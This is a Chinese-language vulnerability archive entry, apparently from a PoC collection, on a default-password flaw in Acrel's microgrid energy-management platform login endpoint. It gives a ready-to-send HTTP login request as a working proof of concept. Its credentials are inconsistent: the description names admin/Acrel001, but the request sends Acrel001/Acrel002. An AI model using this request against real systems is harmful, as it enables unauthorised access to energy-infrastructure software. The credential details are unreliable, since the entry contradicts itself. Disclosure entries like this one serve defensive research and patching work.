---
title: 安科瑞企业微电网能效管理平台 /SubstationWEBV2/user/login 默认口令漏洞
cve: ''
severity: 严重
type: 默认口令
vendor: ''
product: 安科瑞企业微电网能效管理平台
published: '2026-02-28'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/bZXmRb5fy_PCbnALWEpPQYSwWVfLgV36-GRv5q4W75Qi1brPSm9Zz9ozUOESVZQndaMdXh1sZxezZsChuNQ4zp6Z-X9XY9ZXbAco7WfouJBNlalXDbZWge5F9X5L51beng5RN9iH-o7b5wg5-qqK3sJ6T5I
references:
- https://nvd.nist.gov/vuln/detail/CVE-2026-7695
- https://nvd.nist.gov/vuln/detail/CVE-2026-7694
- https://nvd.nist.gov/vuln/detail/CVE-2026-7696
- https://www.sohu.com/a/611473780_120526259
- http://acrel-ecc.cn/fwzc/?type=detail&id=43
- https://vuldb.com/vuln/360864
- https://vuldb.com/vuln/360865
- https://www.redpacketsecurity.com/cve-alert-cve-2026-7695-acrel-electrical-eems-enterprise-power-operation-and-maintenance-cloud-platform/
- https://mondoo.com/vulnerability-intelligence/vulnerability/CVE-2026-7695
---

# 安科瑞企业微电网能效管理平台 /SubstationWEBV2/user/login 默认口令漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/bZXmRb5fy_PCbnALWEpPQYSwWVfLgV36-GRv5q4W75Qi1brPSm9Zz9ozUOESVZQndaMdXh1sZxezZsChuNQ4zp6Z-X9XY9ZXbAco7WfouJBNlalXDbZWge5F9X5L51beng5RN9iH-o7b5wg5-qqK3sJ6T5I) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：默认口令
- **影响产品**：安科瑞企业微电网能效管理平台
- **收录日期**：2026-02-28
- **PoC 状态**：Public

## 描述

安科瑞企业微电网能效管理平台的 /SubstationWEBV2/user/login 接口存在默认口令漏洞。该接口未对用户密码进行有效加密或限制，使用默认的用户名 admin 和密码 Acrel001 即可成功登录。攻击者无需身份验证即可轻松访问系统，获取敏感信息或执行未授权操作。

## PoC

```http
POST /SubstationWEBV2/user/login HTTP/1.1
Host: 
Content-Type: application/x-www-form-urlencoded;charset=UTF-8
Content-Length: 71
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36
Connection: close
Accept: application/json, text/plain, */*
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9
Api-Version: 2.0.0
Response-Msg: chinese
Projecttype: 4

fLoginname=Acrel001&fPassword=Acrel002&loginType=password&projectType=2
```

独立文件：[`pocs/2026/2026_安科瑞企业微电网能效管理平台-substationwebv2-user-login-默认口令漏洞.http`](../../pocs/2026/2026_安科瑞企业微电网能效管理平台-substationwebv2-user-login-默认口令漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://nvd.nist.gov/vuln/detail/CVE-2026-7695
- https://nvd.nist.gov/vuln/detail/CVE-2026-7694
- https://nvd.nist.gov/vuln/detail/CVE-2026-7696
- https://www.sohu.com/a/611473780_120526259
- http://acrel-ecc.cn/fwzc/?type=detail&id=43
- https://vuldb.com/vuln/360864
- https://vuldb.com/vuln/360865
- https://www.redpacketsecurity.com/cve-alert-cve-2026-7695-acrel-electrical-eems-enterprise-power-operation-and-maintenance-cloud-platform/
- https://mondoo.com/vulnerability-intelligence/vulnerability/CVE-2026-7695
